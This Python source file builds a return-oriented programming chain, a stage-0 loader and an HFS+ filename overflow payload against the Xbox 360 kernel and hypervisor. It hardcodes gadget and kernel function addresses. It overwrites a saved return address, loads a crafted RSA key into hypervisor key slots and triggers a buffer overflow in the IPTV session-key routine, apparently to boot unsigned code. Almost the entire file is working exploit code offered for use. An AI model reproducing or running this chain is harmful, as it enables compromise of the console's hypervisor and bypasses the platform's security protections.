"""Generate the IPTV ROP chain, stage-0 and overflow payload."""

import base64
import struct

import rsa

# Retail 17559 kernel/XAM addresses and ROP gadgets.
GADGETS = {
    "rest31": 0x800664B0,
    "rest25": 0x80061B70,
    "rest29": 0x800619B4,
    "mr_r31_r11": 0x800C8748,
    "mr_r31_r3": 0x800661E4,
    "stw_r3": 0x800D986C,
    "stw_r11_r3": 0x800C6690,
    "cf_dispatch": 0x8007B0AC,
    "cf_preload": 0x800F68CC,
    "cf_preload_r4": 0x800F68CC
    + 0x10,  # call_func_preload_r4 == call_func_preload + 0x10
    "lwz_r3": 0x80130F60,
    "lwz_r11": 0x80131E38,
    "las_r3r4_r11": 0x80129B7C,
    # lwz r1,0(r1); mtmsr r8; lwz r12,-8(r1); mtlr r12; blr
    "pivot": 0x80078D90,
}
FUNCS = {
    "memcpy": 0x8010CC40,
    "HvxKeysExSetKey": 0x80108570,
    "HvxCreateImageMapping": 0x800799B0,
    "HvxIptvSetSessionKey": 0x8006FC88,
    "MmAllocatePhysicalMemoryEx": 0x800801D8,
    "DbgBreakPoint": 0x80085EA0,
    "XeKeysReadFile": 0x8010A1B0,
    "ObLookupThreadByThreadId": 0x8008BD30,
    "KeSetAffinityThread": 0x80070378,
    "KeSuspendThread": 0x80070CE0,
    "XamGetCurrentThreadId": 0x8171C598,
}
# CALL_FUNC argument slot offsets.
CF = {"r3": 0x34, "r4": 0x24, "r5": 0x1C, "r6": 0x14, "r7": 0x0C, "r8": 0x04}
# Default CALL_FUNC argument values.
CF_DEF = {
    "r3": 0x31313131,
    "r4": 0x29292929,
    "r5": 0x28282828,
    "r6": 0x27272727,
    "r7": 0x26262626,
    "r8": 0x25252525,
}
LWZ_DISP = 0x30  # lwz_r3_off_r3_disp
LAS_DISP = 0x2EE8  # load-add-store internal displacement

ATTU_IMAGE_SIZE = 0x171000
XELL_ADDRESS = rsa.XELL_ADDRESS

# Fixed physical layout (VA = PHYS_WINDOW + PA).
PHYS_WINDOW = 0xA0000000
CHAIN_PHYS = 0x04000000
CHAIN_BASE = PHYS_WINDOW + CHAIN_PHYS
TEMP_PHYS = CHAIN_PHYS + 0x10000
TEMP_VA = PHYS_WINDOW + TEMP_PHYS
XELL_VA = PHYS_WINDOW + XELL_ADDRESS
# Boot animation thread pointer (AnipBootAnimThread).
ANIP_BOOTANIM_THREAD = 0x8017CDC0
KEY_SLOT = 0x390  # sizeof(XECRYPT_RSAPRV_2048)
AV_KEY = 0x103
AUTH_KEY = 0x104
PAGE_LARGE_PROTECT = 0x2000_0004  # MEM_LARGE_PAGES | PAGE_READWRITE

# Kernel path string for the system-update file.
KERNEL_SYSUPDATE_PATH = 0x8004090C
XELL_PATH = b"\\Device\\Mass0\\xell-2f.bin"
PIVOT_OFF = 0x540  # third call frame's dispatch r1, relative to the stage
OVERFLOW_SAVED_LR_OFF = 0x25A
OVERFLOW_STAGE_OFF = 0x262
OVERFLOW_LENGTH = 0x800

# IPTV hypervisor image info.
ATTU_HV_IMAGE_INFO = base64.b64decode(
    "MbnGeTWhDVOMdPppRGwI04uh3GilbreZT0My0AHNm9xVvTQKy1dyiIO+jDFe+BcUwn/Xh3ze0fSxMFCP"
    "LUi4dXRtz4m38bicDGZ9bk3/zIUB6eGZXTbhuPSUGhYFV1ft7P06YzQuwZnj2l85Z1Wy89aKyg5DAaN5"
    "iyBTITip6bvEhxbrM1uANVzHTspb9uPovsSbFwVaUzZdNZjkHQUhZLaX5N4X0AHVLgJHoHIt0QzFYEt9"
    "uOQbJQTzQ4cMuHAVo4LKDrSdhzj9w3gW9gzV9iwkq3w2VxxdKznul7qHplUAbZiaTY2PEBUgDWVMBJXx"
    "GfNsgEBQw0V4blT0jFxCSAAAAXQQAQAAkgAAAHpP7EBGmIcrv1KCEOaHHAcoJ8l5AAAAAzbdQo/6LPAA"
    "/Qul8+CYFAq3bTWJAAAAAAAAAAAAAAAAAAAAACeD8ZoWFdZJyFOt1ADn9qkAAAAArfwUJl4TL71sZtox"
    "Uac+HRXNyiL/////"
)

BLOB_SIZES = {
    "iptv_hv_image_info": len(ATTU_HV_IMAGE_INFO),
    "iptv_priv_key": len(rsa.PRIV_KEY),
    "iptv_controlled_input": len(rsa.CONTROLLED_INPUT),
}


def build_data_segment(base, file_path=XELL_PATH):
    out = bytearray()
    A = {}

    def align(n):  # 2^n byte boundary
        nonlocal out
        out += b"\x00" * ((2**n - (len(out) % 2**n)) % 2**n)

    def dw(v=0):
        nonlocal out
        out += struct.pack(">I", v & 0xFFFFFFFF)

    def rec(name):
        A[name] = base + len(out)

    rec("_stack_addr_pointer")
    dw(0)  # patched to CHAIN_START in build_chain()
    rec("_scratch_data")
    dw(0)

    rec("_xell_file_path")
    out += file_path
    out += b"\x00"
    align(4)

    rec("_iptv_hv_image_info")
    out += ATTU_HV_IMAGE_INFO
    rec("_iptv_priv_key")
    out += rsa.PRIV_KEY
    rec("_iptv_controlled_input")
    out += rsa.CONTROLLED_INPUT

    # Runtime values for the CPU-0 migration.
    rec("_thread_id")
    dw(0)
    rec("_thread_ptr")
    dw(0)
    rec("_old_affinity")
    dw(0)

    A["_data_segment_end"] = base + len(out)
    return bytes(out), A


class Builder:
    def __init__(self):
        self.words = []  # 32-bit words
        self.patches = []  # (word_index, target_label, reg) resolved after layout

    def add(self, *ws):
        for w in ws:
            self.words.append(w & 0xFFFFFFFF)

    def fill(self, n):
        self.words += [0] * (n // 4)

    def add_patch(self, target_label, reg):
        self.words.append(0)
        self.patches.append((len(self.words) - 1, target_label, reg))

    def to_bytes(self):
        return b"".join(struct.pack(">I", w) for w in self.words)


def emit_call_func(b, func, **r):
    v = {}
    for reg in ("r3", "r4", "r5", "r6", "r7", "r8"):
        v[reg] = (r.get(reg + "h", CF_DEF[reg]), r.get(reg + "l", CF_DEF[reg]))
    b.fill(0x50)
    b.add(0, GADGETS["rest31"], GADGETS["mr_r31_r11"], 0)
    b.fill(0x58)
    b.add(0x30303030, 0x30303030, 0x31313131, 0x31313131, GADGETS["rest25"], 0)
    b.fill(0x50)
    label = len(b.words)  # points at the r8 high word of this call's argument block
    r8, r7, r6, r5, r4, r3 = v["r8"], v["r7"], v["r6"], v["r5"], v["r4"], v["r3"]
    b.add(
        r8[0],
        r8[1],
        r7[0],
        r7[1],
        r6[0],
        r6[1],
        r5[0],
        r5[1],
        r4[0],
        r4[1],
        0x30303030,
        0x30303030,
        r3[0],
        r3[1],
        GADGETS["cf_preload"],
        0,
    )
    b.fill(0x50)
    b.add(0, func, GADGETS["cf_dispatch"], 0)
    return label


def emit_load_add_store(b, addr, offset):
    """Add offset to the word at addr."""
    b.fill(0x50)
    b.add(0, GADGETS["rest31"], GADGETS["mr_r31_r11"], 0)
    b.fill(0x58)
    b.add(0x30303030, 0x30303030, 0x31313131, 0x31313131, GADGETS["rest29"], 0)
    b.fill(0x50)
    b.add(0)
    if isinstance(offset, int):
        b.add(offset)
    else:
        b.add_patch(*offset)
    b.add(0x30303030, 0x30303030, 0x31313131, 0x31313131, GADGETS["cf_preload_r4"], 0)
    b.fill(0x50)
    b.add(0, addr - LAS_DISP, GADGETS["mr_r31_r11"], 0)
    b.fill(0x58)
    b.add(0x30303030, 0x30303030, 0, GADGETS["las_r3r4_r11"], GADGETS["cf_dispatch"], 0)


def emit_write_ptr(b, scratch, base_addr, src, target_label, reg):
    """Copy *src into the argument slot of the call at target_label."""
    b.fill(0x50)
    b.add(0, base_addr - LWZ_DISP, GADGETS["mr_r31_r3"], 0)
    b.fill(0x60)
    b.add(0, GADGETS["lwz_r3"], GADGETS["cf_dispatch"], 0)
    b.fill(0x50)
    b.add(0, scratch, GADGETS["stw_r3"], 0)
    emit_load_add_store(b, scratch, (target_label, reg))
    b.fill(0x50)
    b.add(0, src, GADGETS["mr_r31_r3"], 0)
    b.fill(0x60)
    b.add(0, GADGETS["lwz_r11"], GADGETS["cf_dispatch"], 0)
    b.fill(0x50)
    b.add(0, scratch - LWZ_DISP, GADGETS["mr_r31_r3"], 0)
    b.fill(0x60)
    b.add(0, GADGETS["lwz_r3"], GADGETS["cf_dispatch"], 0)
    b.fill(0x50)
    b.add(0, GADGETS["stw_r11_r3"], GADGETS["cf_dispatch"], 0)


def emit_dbg_break(b):
    b.fill(0x50)
    b.add(0, FUNCS["DbgBreakPoint"], GADGETS["cf_dispatch"], 0)
    b.fill(0x50)
    b.add(0x31313131, 0x31313131, GADGETS["rest31"], 0)


def build_chain_words(DATA):
    b = Builder()
    labels = {}
    base = DATA["stack_addr_pointer"]
    scratch = DATA["scratch_data"]

    # Allocate the temp page.
    emit_call_func(
        b,
        FUNCS["MmAllocatePhysicalMemoryEx"],
        r3h=0,
        r3l=1,
        r4h=0,
        r4l=0x10000,
        r5h=0,
        r5l=PAGE_LARGE_PROTECT,
        r6h=0,
        r6l=TEMP_PHYS,
        r7h=0,
        r7l=TEMP_PHYS + 0x10000,
        r8h=0,
        r8l=0x1000,
    )

    # Allocate the xell page.
    emit_call_func(
        b,
        FUNCS["MmAllocatePhysicalMemoryEx"],
        r3h=0,
        r3l=1,
        r4h=0,
        r4l=0x40000,
        r5h=0,
        r5l=PAGE_LARGE_PROTECT,
        r6h=0,
        r6l=XELL_ADDRESS,
        r7h=0,
        r7l=XELL_ADDRESS + 0x40000,
        r8h=0,
        r8l=0x1000,
    )

    # Read xell-2f.bin into the xell page.
    emit_call_func(
        b,
        FUNCS["XeKeysReadFile"],
        r3h=0,
        r3l=DATA["xell_file_path"],
        r4h=0,
        r4l=XELL_VA,
        r5h=0,
        r5l=0x40000,
        r6h=0,
        r6l=0,
        r7h=0,
        r7l=0,
    )

    # Copy HV image info.
    emit_call_func(
        b,
        FUNCS["memcpy"],
        r3h=0,
        r3l=TEMP_VA,
        r4h=0,
        r4l=DATA["iptv_hv_image_info"],
        r5h=0,
        r5l=BLOB_SIZES["iptv_hv_image_info"],
    )

    # Create the hypervisor image mapping.
    emit_call_func(
        b,
        FUNCS["HvxCreateImageMapping"],
        r3h=0,
        r3l=1,
        r4h=0,
        r4l=TEMP_PHYS,
        r5h=0,
        r5l=ATTU_IMAGE_SIZE,
        r6h=0,
        r6l=ATTU_IMAGE_SIZE,
    )

    # Copy the crafted CRT key.
    emit_call_func(
        b,
        FUNCS["memcpy"],
        r3h=0,
        r3l=TEMP_VA,
        r4h=0,
        r4l=DATA["iptv_priv_key"],
        r5h=0,
        r5l=BLOB_SIZES["iptv_priv_key"],
    )

    # Set the AUTH and AV keyslots.
    emit_call_func(
        b,
        FUNCS["HvxKeysExSetKey"],
        r3h=0,
        r3l=AUTH_KEY,
        r4h=0,
        r4l=TEMP_PHYS + KEY_SLOT,
        r5h=0,
        r5l=KEY_SLOT,
    )
    emit_call_func(
        b,
        FUNCS["HvxKeysExSetKey"],
        r3h=0,
        r3l=AV_KEY,
        r4h=0,
        r4l=TEMP_PHYS,
        r5h=0,
        r5l=KEY_SLOT,
    )

    # Copy the controlled input.
    emit_call_func(
        b,
        FUNCS["memcpy"],
        r3h=0,
        r3l=TEMP_VA,
        r4h=0,
        r4l=DATA["iptv_controlled_input"],
        r5h=0,
        r5l=BLOB_SIZES["iptv_controlled_input"],
    )

    # Suspend the boot animation thread.
    emit_write_ptr(b, scratch, base, ANIP_BOOTANIM_THREAD, "suspend_anim", "r3")
    labels["suspend_anim"] = emit_call_func(
        b, FUNCS["KeSuspendThread"], r3h=0, r3l=0x41414141
    )

    # Move this thread to hardware thread 0 (PIR 0) for xell.
    emit_call_func(b, FUNCS["XamGetCurrentThreadId"])
    b.fill(0x50)
    b.add(0, DATA["thread_id"], GADGETS["stw_r3"], 0)
    emit_write_ptr(b, scratch, base, DATA["thread_id"], "lookup_thread", "r3")
    labels["lookup_thread"] = emit_call_func(
        b,
        FUNCS["ObLookupThreadByThreadId"],
        r3h=0,
        r3l=0x41414141,
        r4h=0,
        r4l=DATA["thread_ptr"],
    )
    emit_write_ptr(b, scratch, base, DATA["thread_ptr"], "set_affinity", "r3")
    labels["set_affinity"] = emit_call_func(
        b,
        FUNCS["KeSetAffinityThread"],
        r3h=0,
        r3l=0x41414141,
        r4h=0,
        r4l=1,
        r5h=0,
        r5l=DATA["old_affinity"],
    )

    # Run the RSA decrypt (overflows the hypervisor buffer).
    emit_call_func(
        b,
        FUNCS["HvxIptvSetSessionKey"],
        r3h=0,
        r3l=0,
        r4h=0,
        r4l=AV_KEY,
        r5h=0,
        r5l=TEMP_PHYS,
        r6h=0,
        r6l=BLOB_SIZES["iptv_controlled_input"],
    )

    emit_dbg_break(b)
    return b, labels


def generate(base, file_path=XELL_PATH):
    data_bytes, A = build_data_segment(base, file_path)
    DATA = {
        n: A["_" + n]
        for n in (
            "stack_addr_pointer",
            "scratch_data",
            "xell_file_path",
            "iptv_hv_image_info",
            "iptv_priv_key",
            "iptv_controlled_input",
            "thread_id",
            "thread_ptr",
            "old_affinity",
        )
    }
    pad = b"\x00" * 0x8000
    pivot = struct.pack(">II", GADGETS["rest31"], 0)
    b, labels = build_chain_words(DATA)
    for word_idx, target_label, reg in b.patches:
        slot = labels[target_label] * 4 + CF[reg]
        b.words[word_idx] = slot & 0xFFFFFFFF
    return data_bytes + pad + pivot + b.to_bytes()


def chain_start_offset(file_path=XELL_PATH):
    """Return the ROP chain offset within the chain blob."""
    data_bytes, _ = build_data_segment(0, file_path)
    return len(data_bytes) + 0x8000 + 8


CHAIN_START_OFF = chain_start_offset()
CHAIN_START = CHAIN_BASE + CHAIN_START_OFF


def build_chain():
    chain = bytearray(generate(CHAIN_BASE, XELL_PATH))
    # Patch stack_addr_pointer with the runtime chain address.
    chain[0:4] = struct.pack(">I", CHAIN_START)
    if chain[CHAIN_START_OFF - 8 : CHAIN_START_OFF - 4] != struct.pack(
        ">I", GADGETS["rest31"]
    ):
        raise RuntimeError(f"chain pivot pair is not at {CHAIN_START_OFF - 8:#x}")
    return bytes(chain)


def build_stage0():
    b = Builder()
    emit_call_func(
        b,
        FUNCS["MmAllocatePhysicalMemoryEx"],
        r3h=0,
        r3l=1,
        r4h=0,
        r4l=0x10000,
        r5h=0,
        r5l=PAGE_LARGE_PROTECT,
        r6h=0,
        r6l=CHAIN_PHYS,
        r7h=0,
        r7l=CHAIN_PHYS + 0x10000,
        r8h=0,
        r8l=0x1000,
    )
    emit_call_func(
        b,
        FUNCS["XeKeysReadFile"],
        r3h=0,
        r3l=KERNEL_SYSUPDATE_PATH,
        r4h=0,
        r4l=CHAIN_BASE,
        r5h=0,
        r5l=0x10000,
        r6h=0,
        r6l=0,
        r7h=0,
        r7l=0,
    )
    emit_call_func(b, GADGETS["pivot"], r8h=0, r8l=0x9030)
    stage = bytearray(b.to_bytes())
    if len(stage) != PIVOT_OFF:
        raise RuntimeError(f"unexpected stage-0 frame size {len(stage):#x}")
    stage += b"\0" * 4
    stage[PIVOT_OFF : PIVOT_OFF + 4] = struct.pack(">I", CHAIN_START)
    return bytes(stage)


def build_overflow_payload():
    # HfspFsdCreate saved LR and stage-0 offsets from the name buffer.
    stage = build_stage0()
    payload = bytearray(OVERFLOW_LENGTH)
    payload[OVERFLOW_SAVED_LR_OFF : OVERFLOW_SAVED_LR_OFF + 4] = struct.pack(
        ">I", GADGETS["rest31"]
    )
    payload[OVERFLOW_STAGE_OFF : OVERFLOW_STAGE_OFF + len(stage)] = stage
    if OVERFLOW_STAGE_OFF + len(stage) > OVERFLOW_LENGTH:
        raise RuntimeError("stage-0 does not fit in the HFS+ record")
    return bytes(payload)
